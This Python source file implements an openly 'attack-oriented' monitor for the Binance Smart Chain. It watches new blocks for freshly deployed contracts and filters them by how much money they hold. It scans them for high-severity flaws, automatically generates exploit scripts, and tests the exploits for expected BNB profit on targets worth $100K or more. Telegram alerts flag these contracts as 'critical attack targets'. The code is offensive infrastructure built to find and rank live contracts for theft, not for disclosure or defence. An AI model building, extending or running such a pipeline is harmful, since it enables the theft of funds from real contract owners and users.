"""
实时监控器 (攻击导向) - 监控 BSC 新合约并自动生成攻击报告
"""

import asyncio
import websockets
import json
from web3 import Web3
from typing import Dict, Optional
import logging
from datetime import datetime

from src.offensive.fund_pool_detector import FundPoolDetector
from src.offensive.multi_contract_analyzer import MultiContractAnalyzer
from src.offensive.exploit_generator import ExploitGenerator
from src.offensive.poc_tester import PoCTester
from src.offensive.attack_reporter import AttackReporter
from src.scanner import Scanner
from src.telegram_pusher import TelegramPusher

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)


class OffensiveMonitor:
    def __init__(self):
        # Web3 连接
        self.w3 = Web3(Web3.HTTPProvider("https://bsc-dataseed.binance.org/"))
        self.wss_url = "wss://bsc.publicnode.com"
        
        # 攻击模块
        self.fund_detector = FundPoolDetector(self.w3)
        self.multi_analyzer = MultiContractAnalyzer(self.w3)
        self.exploit_gen = ExploitGenerator()
        self.poc_tester = PoCTester()
        self.attack_reporter = AttackReporter()
        
        # 扫描器
        self.scanner = Scanner()
        
        # Telegram 推送
        self.telegram = TelegramPusher()
        
        # 过滤配置
        self.MIN_FUND_VALUE = 1000  # $1000 最小价值
        self.CRITICAL_VALUE = 100000  # $100K 立即告警
        
        # 统计
        self.stats = {
            "blocks_processed": 0,
            "contracts_detected": 0,
            "high_value_targets": 0,
            "exploits_generated": 0,
            "successful_pocs": 0
        }
    
    async def start(self):
        """启动监控"""
        logger.info("🚀 启动攻击导向监控器")
        logger.info(f"最小资金池价值: ${self.MIN_FUND_VALUE}")
        logger.info(f"关键价值阈值: ${self.CRITICAL_VALUE}")
        
        while True:
            try:
                async with websockets.connect(self.wss_url) as ws:
                    # 订阅新区块
                    await ws.send(json.dumps({
                        "jsonrpc": "2.0",
                        "id": 1,
                        "method": "eth_subscribe",
                        "params": ["newHeads"]
                    }))
                    
                    subscription_response = await ws.recv()
                    logger.info(f"订阅成功: {subscription_response}")
                    
                    # 监听新区块
                    async for message in ws:
                        await self._process_message(message)
            
            except Exception as e:
                logger.error(f"WebSocket 连接失败: {e}")
                logger.info("5 秒后重连...")
                await asyncio.sleep(5)
    
    async def _process_message(self, message: str):
        """处理 WebSocket 消息"""
        try:
            data = json.loads(message)
            
            if "params" not in data:
                return
            
            block_data = data["params"]["result"]
            block_number = int(block_data["number"], 16)
            
            self.stats["blocks_processed"] += 1
            logger.info(f"📦 处理区块 #{block_number}")
            
            # 获取区块详情
            block = self.w3.eth.get_block(block_number, full_transactions=True)
            
            # 检测新合约
            for tx in block.transactions:
                if tx['to'] is None:  # 合约创建
                    await self._handle_new_contract(tx, block_number)
        
        except Exception as e:
            logger.error(f"处理消息失败: {e}")
    
    async def _handle_new_contract(self, tx: Dict, block_number: int):
        """处理新合约"""
        try:
            # 计算合约地址
            contract_address = self.w3.eth.get_transaction_receipt(tx['hash'])['contractAddress']
            
            if not contract_address:
                return
            
            self.stats["contracts_detected"] += 1
            logger.info(f"🆕 发现新合约: {contract_address}")
            
            # 1. 资金池检测
            fund_info = self.fund_detector.detect(contract_address)
            
            if not fund_info["has_funds"]:
                logger.info(f"⏭️ 跳过 (资金池价值 ${fund_info['total_value_usd']:.2f} < ${self.MIN_FUND_VALUE})")
                return
            
            logger.info(f"💰 高价值目标: ${fund_info['total_value_usd']:,.2f} ({fund_info['priority']})")
            self.stats["high_value_targets"] += 1
            
            # 2. 获取合约信息
            contract_info = self._get_contract_info(contract_address)
            
            # 3. 多合约分析
            multi_info = self.multi_analyzer.analyze(
                contract_address,
                contract_info.get("source_code")
            )
            
            # 4. 深度扫描
            logger.info(f"🔍 开始深度扫描...")
            scan_result = self.scanner.scan(contract_address, use_ai=True)
            
            # 5. 筛选高危漏洞
            critical_vulns = [
                v for v in scan_result.get("findings", [])
                if v.get("severity") in ["CRITICAL", "HIGH"]
            ]
            
            if not critical_vulns:
                logger.info(f"✅ 未发现高危漏洞")
                return
            
            logger.info(f"🐛 发现 {len(critical_vulns)} 个高危漏洞")
            
            # 6. 为每个漏洞生成攻击脚本
            for vuln in critical_vulns:
                await self._generate_exploit(
                    contract_info,
                    vuln,
                    fund_info,
                    multi_info
                )
            
            # 7. 关键目标立即推送
            if fund_info["total_value_usd"] >= self.CRITICAL_VALUE:
                await self._push_critical_alert(
                    contract_address,
                    fund_info,
                    critical_vulns
                )
        
        except Exception as e:
            logger.error(f"处理新合约失败 {contract_address}: {e}")
    
    async def _generate_exploit(
        self,
        contract_info: Dict,
        vulnerability: Dict,
        fund_info: Dict,
        multi_info: Dict
    ):
        """生成攻击脚本"""
        try:
            logger.info(f"⚔️ 生成攻击脚本: {vulnerability['rule_id']}")
            
            # 1. 生成 PoC
            exploit_code = self.exploit_gen.generate(vulnerability, contract_info)
            self.stats["exploits_generated"] += 1
            
            # 2. 本地测试 (可选，耗时较长)
            test_result = {"success": False, "profit_bnb": 0, "gas_used": 0, "logs": "", "errors": "未测试"}
            
            # 如果是关键目标，执行测试
            if fund_info["total_value_usd"] >= self.CRITICAL_VALUE:
                logger.info(f"🧪 执行 PoC 测试...")
                test_result = self.poc_tester.test(
                    exploit_code,
                    contract_info["address"],
                    contract_info.get("name", "Target")
                )
                
                if test_result["success"]:
                    self.stats["successful_pocs"] += 1
                    logger.info(f"✅ PoC 测试成功! 预期收益: {test_result['profit_bnb']:.4f} BNB")
                else:
                    logger.warning(f"❌ PoC 测试失败")
            
            # 3. 生成攻击报告
            report_path = self.attack_reporter.generate(
                contract_info,
                vulnerability,
                exploit_code,
                test_result,
                fund_info,
                multi_info
            )
            
            logger.info(f"📄 攻击报告已生成: {report_path}")
        
        except Exception as e:
            logger.error(f"生成攻击脚本失败: {e}")
    
    async def _push_critical_alert(
        self,
        address: str,
        fund_info: Dict,
        vulnerabilities: list
    ):
        """推送关键告警"""
        try:
            message = f"""🚨 **关键攻击目标**

**合约地址**: `{address}`
**资金池价值**: ${fund_info['total_value_usd']:,.2f}
**优先级**: {fund_info['priority']}

**漏洞数量**: {len(vulnerabilities)}
"""
            
            for vuln in vulnerabilities[:3]:  # 只显示前 3 个
                message += f"\n- {vuln['rule_id']} ({vuln['severity']})"
            
            message += f"\n\n⏰ 发现时间: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            
            self.telegram.push(message)
            logger.info(f"📱 已推送 Telegram 告警")
        
        except Exception as e:
            logger.error(f"推送告警失败: {e}")
    
    def _get_contract_info(self, address: str) -> Dict:
        """获取合约信息"""
        try:
            # 获取字节码
            bytecode = self.w3.eth.get_code(address)
            
            # 获取余额
            balance = self.w3.eth.get_balance(address)
            
            # 尝试获取源码 (从 BSCScan)
            source_code = None  # TODO: 实现 BSCScan API 调用
            
            return {
                "address": address,
                "bytecode": bytecode.hex(),
                "balance_bnb": balance / 1e18,
                "source_code": source_code,
                "name": "Unknown"
            }
        
        except Exception as e:
            logger.error(f"获取合约信息失败: {e}")
            return {
                "address": address,
                "bytecode": "",
                "balance_bnb": 0,
                "source_code": None,
                "name": "Unknown"
            }
    
    def print_stats(self):
        """打印统计信息"""
        print("\n" + "="*60)
        print("📊 监控统计")
        print("="*60)
        print(f"处理区块数: {self.stats['blocks_processed']}")
        print(f"检测到合约: {self.stats['contracts_detected']}")
        print(f"高价值目标: {self.stats['high_value_targets']}")
        print(f"生成攻击脚本: {self.stats['exploits_generated']}")
        print(f"成功 PoC: {self.stats['successful_pocs']}")
        print("="*60)


async def main():
    """主函数"""
    monitor = OffensiveMonitor()
    
    try:
        await monitor.start()
    except KeyboardInterrupt:
        logger.info("\n⏹️ 停止监控")
        monitor.print_stats()


if __name__ == "__main__":
    asyncio.run(main())
